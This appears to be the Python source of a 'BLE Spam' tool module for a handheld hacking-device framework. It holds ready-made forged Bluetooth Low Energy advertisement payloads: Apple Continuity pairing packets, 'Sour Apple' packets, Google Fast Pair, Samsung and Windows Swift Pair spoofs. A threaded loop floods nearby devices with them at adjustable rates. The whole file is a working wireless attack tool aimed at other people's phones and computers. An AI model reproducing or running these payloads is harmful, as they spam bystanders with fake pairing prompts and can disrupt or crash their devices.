from __future__ import annotations

import os
import random
import threading
import time
from typing import Any, Callable


from flint.core.dependency import Dependency
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.display.theme import SUCCESS
from flint.ui.key_hints import render_key_hints
from flint.ui.primitives import HEADER_H, draw_badge, draw_tool_header
from pixie.screens.param_screen import ParamDef
from pixie.screens.warning_screen import WarningScreen
from flint.ui.theme import Theme

MODES = ["Apple", "Samsung", "Google", "Windows", "ALL"]
SPEEDS = [150, 80, 30, 10, 0]
SPEED_LABELS = ["Slow", "Med", "Fast", "Vfast", "Max"]

APPLE_PAYLOADS: list[tuple[str, bytes]] = [
    ("AirPods",           bytes([0x4C,0x00,0x07,0x19,0x07,0x02,0x55]) + bytes(22)),
    ("AirPods Pro",       bytes([0x4C,0x00,0x07,0x19,0x07,0x0E,0x55]) + bytes(22)),
    ("AirPods Max",       bytes([0x4C,0x00,0x07,0x19,0x07,0x0A,0x55]) + bytes(22)),
    ("AirPods Gen 2",     bytes([0x4C,0x00,0x07,0x19,0x07,0x0F,0x55]) + bytes(22)),
    ("AirPods Gen 3",     bytes([0x4C,0x00,0x07,0x19,0x07,0x13,0x55]) + bytes(22)),
    ("AirPods Pro Gen 2", bytes([0x4C,0x00,0x07,0x19,0x07,0x14,0x55]) + bytes(22)),
    ("Beats Solo Pro",    bytes([0x4C,0x00,0x07,0x19,0x07,0x0C,0x55]) + bytes(22)),
    ("Beats Studio Buds", bytes([0x4C,0x00,0x07,0x19,0x07,0x11,0x55]) + bytes(22)),
    ("Beats Fit Pro",     bytes([0x4C,0x00,0x07,0x19,0x07,0x12,0x55]) + bytes(22)),
    ("Beats Buds+",       bytes([0x4C,0x00,0x07,0x19,0x07,0x16,0x55]) + bytes(22)),
    ("AppleTV Setup",     bytes([0x4C,0x00,0x04,0x04,0x2A,0x00,0x00]) + bytes(22)),
    ("Setup New Phone",   bytes([0x4C,0x00,0x04,0x04,0x2A,0x01,0x00]) + bytes(22)),
    ("Apple Watch",       bytes([0x4C,0x00,0x07,0x19,0x07,0x0B,0x55]) + bytes(22)),
    ("iPad",              bytes([0x4C,0x00,0x04,0x04,0x2A,0x02,0x00]) + bytes(22)),
    ("iPhone",            bytes([0x4C,0x00,0x04,0x04,0x2A,0x03,0x00]) + bytes(22)),
    ("MacBook",           bytes([0x4C,0x00,0x04,0x04,0x2A,0x04,0x00]) + bytes(22)),
    ("HomePod",           bytes([0x4C,0x00,0x07,0x19,0x07,0x09,0x55]) + bytes(22)),
    ("BeatsX",            bytes([0x4C,0x00,0x07,0x19,0x07,0x05,0x55]) + bytes(22)),
    ("Beats Pill+",       bytes([0x4C,0x00,0x07,0x19,0x07,0x08,0x55]) + bytes(22)),
    ("Powerbeats3",       bytes([0x4C,0x00,0x07,0x19,0x07,0x06,0x55]) + bytes(22)),
    ("Powerbeats Pro",    bytes([0x4C,0x00,0x07,0x19,0x07,0x0B,0x55]) + bytes(22)),
    ("Beats Studio3",     bytes([0x4C,0x00,0x07,0x19,0x07,0x07,0x55]) + bytes(22)),
]

SOUR_APPLE_TYPES = [0x27, 0x09, 0x02, 0x1E, 0x2B, 0x2D, 0x2F, 0x01, 0x06, 0x20, 0xC0]

FASTPAIR_MODELS = [
    b"\x2C\x01\x00",
    b"\xDA\x2B\x00",
    b"\x8B\x66\x00",
    b"\x06\xB7\x00",
    b"\x72\xEF\x00",
    b"\x30\x56\x00",
    b"\xF5\x25\x00",
    b"\xE4\x2D\x00",
    b"\x39\x48\x00",
    b"\x51\x30\x00",
    b"\xC9\x9D\x00",
    b"\x0A\xAB\x00",
    b"\xED\x73\x00",
    b"\x09\x64\x00",
    b"\xCB\x01\x00",
]

SAMSUNG_MODELS = [
    0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08,
    0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13, 0x14, 0x15,
    0x16, 0x17, 0x18, 0x1B, 0x1C, 0x1D, 0x1E, 0x20,
]

SWIFTPAIR_NAMES = [
    "Speaker", "Keyboard", "Mouse", "Headset", "Earbuds",
    "Gamepad", "FBI Van", "NSA Mic", "AirPods", "Buds Pro",
    "Free BT", "HACK", "Skynet", "HAL9000",
]


def _build_sour_apple() -> bytes:
    sub = random.choice(SOUR_APPLE_TYPES)
    pkt = bytearray([0x10, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC1, sub])
    pkt += os.urandom(3)
    pkt += bytes([0x00, 0x00, 0x10])
    pkt += os.urandom(3)
    return bytes(pkt)


def _build_fastpair(model_bytes: bytes) -> bytes:
    return bytes([
        0x02, 0x01, 0x06,
        0x06, 0x16,
        0x2C, 0xFE,
    ]) + model_bytes


def _build_samsung(model: int) -> bytes:
    return bytes([
        0x0E, 0xFF,
        0x75, 0x00,
        0x01, 0x00, 0x02, 0x00,
        0x01, 0x01, 0xFF, 0x00,
        0x00, 0x43,
        model,
    ])


def _build_swiftpair(name: str) -> bytes:
    name_b = name.encode("utf-8")[:10]
    vendor = bytes([0x06, 0x00, 0x03, 0x00, 0x80])
    adv = bytearray([0x02, 0x01, 0x06])
    adv += bytes([len(vendor) + 1, 0xFF]) + vendor
    adv += bytes([len(name_b) + 1, 0x08]) + name_b
    return bytes(adv[:31])


def _build_apple_adv(name: str, data: bytes) -> bytes:
    full = bytearray(31)
    full[0] = len(data) + 1
    full[1] = 0xFF
    full[2:2 + len(data)] = data
    return bytes(full)


_MODE_TARGETS = {
    "Apple":   "iOS, macOS, Beats",
    "Samsung": "Galaxy Buds, Watches",
    "Google":  "Android Fast Pair devices",
    "Windows": "Swift Pair devices",
    "ALL":     "multi-platform",
}


@flint_tool
class BleSpamTool:
    id = "ble_spam"
    name = "BLE Spam"
    category = "Bluetooth"
    icon = None
    help_text = """\
Floods nearby devices with Bluetooth Low Energy advertisement packets.

# Controls
OK      Start / stop spam
◄ ►     Switch target type
▲▼      Change speed
BACK    Exit
"""
    dependencies = [Dependency(name="hcitool", required=True)]

    cli_params: list[ParamDef] = [
        ParamDef(key="mode", label="Mode", type="enum", default=MODES[0], choices=list(MODES)),
        ParamDef(key="speed", label="Speed", type="enum",
                  default=SPEED_LABELS[2], choices=list(SPEED_LABELS)),
    ]

    def __init__(self) -> None:
        self._mode_idx = 0
        self._speed_idx = 2
        self._running = False
        self._packets = 0
        self._last_device = ""
        self._lock = threading.Lock()
        self._thread: threading.Thread | None = None
        self._ctx: Any = None
        self._warning = WarningScreen()

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._warning = WarningScreen()

    def deinit(self, ctx: Any) -> None:
        self._running = False
        self._ctx = None
        if self._thread is not None:
            self._thread.join(timeout=0.3)
            self._thread = None

    def on_key(self, ctx: Any, key: str) -> str | None:
        if not self._warning.acknowledged:
            return self._warning.on_key(key)

        if key == "BACK":
            if self._running:
                self._running = False
            return "BACK"

        if key == "OK":
            if self._running:
                self._running = False
            else:
                self._start_spam()
            return None

        if key == "RIGHT":
            with self._lock:
                self._mode_idx = (self._mode_idx + 1) % len(MODES)
            return None

        if key == "LEFT":
            with self._lock:
                self._mode_idx = (self._mode_idx - 1) % len(MODES)
            return None

        if key == "UP":
            with self._lock:
                self._speed_idx = max(0, self._speed_idx - 1)
            return None

        if key == "DOWN":
            with self._lock:
                self._speed_idx = min(len(SPEEDS) - 1, self._speed_idx + 1)
            return None

        return None

    def render(self, c: ScaledDraw, img, theme: Any = None) -> None:
        _t = theme or Theme()
        if not self._warning.acknowledged:
            self._warning.render(c, img, _t)
            return

        c.rectangle([(0, 0), (img.width, img.height)], fill=_t.bg)
        draw_tool_header(c, img, "BLE SPAM", title_color=_t.accent, bg_color=_t.status_bg)

        if self._running:
            self._draw_running_layout(c, img, _t)
        else:
            self._draw_idle_layout(c, img, _t)

    def _draw_idle_layout(self, c: ScaledDraw, img, _t: Theme) -> None:
        y = HEADER_H + 4
        font_sm = _default_font(_t.font_size_sm)
        font_xs = _default_font(_t.font_size_xs)

        mode_label = MODES[self._mode_idx]
        speed_label = f"{SPEED_LABELS[self._speed_idx]} ({SPEEDS[self._speed_idx]}ms)"
        target = _MODE_TARGETS.get(MODES[self._mode_idx], "")

        c.text((4, y), f"MODE   [{mode_label}  ◄ ►]", fill=_t.fg, font=font_sm)
        y += 16
        c.text((4, y), f"SPEED  [{speed_label}  ▲▼]", fill=_t.fg, font=font_sm)
        y += 16

        if target:
            c.text((4, y + 4), f"Targets: {target}", fill=_t.muted, font=font_xs)
            y += 16

        c.text((4, y + 4), "[OK Start]", fill=SUCCESS, font=font_sm)

        render_key_hints(c, img, [
            ("◄ ►", "Mode"),
            ("▲▼", "Speed"),
            ("OK", "Start"),
            ("BACK", "Exit"),
        ], text_color=_t.muted)

    def _draw_running_layout(self, c: ScaledDraw, img, _t: Theme) -> None:
        with self._lock:
            packets = self._packets
            last_device = self._last_device

        w = img.width
        y = HEADER_H + 4
        font_sm = _default_font(_t.font_size_sm)

        # draw_badge defaults to font_size_xs internally — measure with the
        # same font instead of a flat "6px per char" guess (ADR-0020).
        badge_w = int(_default_font(_t.font_size_xs).getlength("ACTIVE")) + 8
        draw_badge(img, (w - badge_w - 4, 3, w - 4, HEADER_H - 3), "ACTIVE", variant="success")

        mode_label = MODES[self._mode_idx]
        speed_label = f"{SPEED_LABELS[self._speed_idx]} ({SPEEDS[self._speed_idx]}ms)"

        c.text((4, y), f"Mode:   {mode_label}", fill=_t.fg, font=font_sm)
        y += 14
        c.text((4, y), f"Speed:  {speed_label}", fill=_t.fg, font=font_sm)
        y += 14
        c.text((4, y), f"Pkts:   {packets}", fill=_t.fg, font=font_sm)
        y += 14
        c.text((4, y), f"Last:   {last_device}", fill=_t.muted, font=font_sm)

        render_key_hints(c, img, [
            ("OK", "Stop"),
            ("◄ ►", "Mode"),
            ("▲▼", "Speed"),
            ("BACK", "Exit"),
        ], text_color=_t.muted)

    def _start_spam(self) -> None:
        self._running = True
        self._packets = 0
        self._last_device = ""
        self._thread = threading.Thread(target=self._worker, daemon=True)
        self._thread.start()

    def _worker(self) -> None:
        while self._running:
            try:
                with self._lock:
                    mode_idx = self._mode_idx
                    speed_idx = self._speed_idx
                adv, label, connectable = self._pick_payload(mode_idx)
                if self._ctx is not None:
                    self._ctx.hal.bt_ble_adv_once(adv, connectable)
                with self._lock:
                    self._packets += 1
                    self._last_device = label
                delay = SPEEDS[speed_idx] / 1000.0
                if delay > 0:
                    time.sleep(delay)
            except Exception:
                with self._lock:
                    self._last_device = "ERROR"
                if self._running:
                    time.sleep(0.5)

    def _pick_payload(self, mode_idx: int) -> tuple[bytes, str, bool]:
        mode = MODES[mode_idx]
        if mode == "Apple" or mode == "ALL":
            sub_mode = random.randint(0, 1)
            if sub_mode == 0 and (mode == "Apple" or (mode == "ALL" and random.random() < 0.7)):
                name, data = random.choice(APPLE_PAYLOADS)
                return _build_apple_adv(name, data), name, False

        if mode == "Apple" or (mode == "ALL" and random.random() < 0.5):
            return _build_sour_apple(), "SourApple", False

        if mode == "Samsung" or (mode == "ALL" and random.random() < 0.33):
            model = random.choice(SAMSUNG_MODELS)
            return _build_samsung(model), f"Samsung {model:02X}", False

        if mode == "Google" or (mode == "ALL" and random.random() < 0.5):
            model_bytes = random.choice(FASTPAIR_MODELS)
            return _build_fastpair(model_bytes), "FastPair", False

        name = random.choice(SWIFTPAIR_NAMES)
        return _build_swiftpair(name), name, True

    # --- CLI support (Track 2) ------------------------------------------------

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._running:
            emit({"type": "line", "text": "ble spam is already running"})
            return

        self._ctx = ctx
        mode = str(args.get("mode", MODES[0]))
        speed = str(args.get("speed", SPEED_LABELS[2]))
        self._mode_idx = MODES.index(mode) if mode in MODES else 0
        self._speed_idx = SPEED_LABELS.index(speed) if speed in SPEED_LABELS else 2

        self._start_spam()
        emit({"type": "line",
              "text": f"ble spam started: mode={MODES[self._mode_idx]} "
                      f"speed={SPEED_LABELS[self._speed_idx]}"})

        while self._running and not should_stop():
            time.sleep(0.5)

        self._running = False
        if self._thread is not None:
            self._thread.join(timeout=0.3)
            self._thread = None

        with self._lock:
            packets = self._packets
            last_device = self._last_device
        emit({"type": "result", "data": {"packets": packets, "last_device": last_device}})
